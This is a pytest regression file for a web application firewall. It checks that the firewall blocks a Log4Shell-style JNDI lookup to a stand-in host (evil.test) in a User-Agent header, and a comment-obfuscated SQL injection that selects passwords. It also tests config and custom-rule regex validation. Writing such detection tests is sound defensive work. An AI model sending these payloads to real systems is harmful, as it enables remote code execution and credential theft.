"""Round 3 hardening regression tests: header truncation bypass, SQL comments, CLI model wiring, rule_generator."""
from __future__ import annotations

import pytest

from rule_generator import RuleGenerator
from waf.core.config import WAFConfig
from waf.core.models import Decision, RequestEnvelope
from waf.edge.pipeline import EdgeWAF


def test_header_not_truncated_by_large_body():
    waf = EdgeWAF(WAFConfig())
    large_body = b"a=" + (b"x" * 70_000)
    req = RequestEnvelope(
        request_id="hdr-trunc-1",
        method="POST",
        scheme="https",
        host="app.local",
        path="/api/submit",
        query="",
        headers={"User-Agent": "${jndi:ldap://evil.test/exploit}"},
        body=large_body,
        source_ip="198.51.100.77",
    )
    res = waf.analyze(req)
    assert res.decision is Decision.BLOCK
    assert "WAF-JNDI-001" in res.rule_ids


def test_sql_block_comment_with_asterisk_inside():
    waf = EdgeWAF(WAFConfig())
    req = RequestEnvelope(
        request_id="sql-star-1",
        method="GET",
        scheme="https",
        host="app.local",
        path="/search",
        query="q=1 UNION/* * */SELECT password FROM users",
        headers={},
        body=b"",
        source_ip="198.51.100.78",
    )
    res = waf.analyze(req)
    assert res.decision is Decision.BLOCK
    assert "WAF-SQL-001" in res.rule_ids


def test_config_model_artifact_wiring():
    cfg = WAFConfig.from_env({"WAF_MODEL_ARTIFACT": "models/custom_artifact.joblib"})
    assert cfg.model_artifact == "models/custom_artifact.joblib"


def test_rule_generator_custom_rule_validates_regex():
    gen = RuleGenerator()
    rule = gen.generate_custom_rule(
        name="Detect Test Token",
        description="Test custom rule",
        pattern=r"(?i)secret_token=\w+",
        threat_level="high",
        actions=["block"],
    )
    assert rule.rule_id.startswith("RULE-CUSTOM-")
    with pytest.raises(ValueError):
        gen.generate_custom_rule(
            name="Empty Pattern",
            description="Should fail",
            pattern="",
            threat_level="low",
            actions=["log"],
        )
    with pytest.raises(Exception):
        gen.generate_custom_rule(
            name="Bad Regex",
            description="Unclosed bracket",
            pattern="[unclosed",
            threat_level="low",
            actions=["log"],
        )
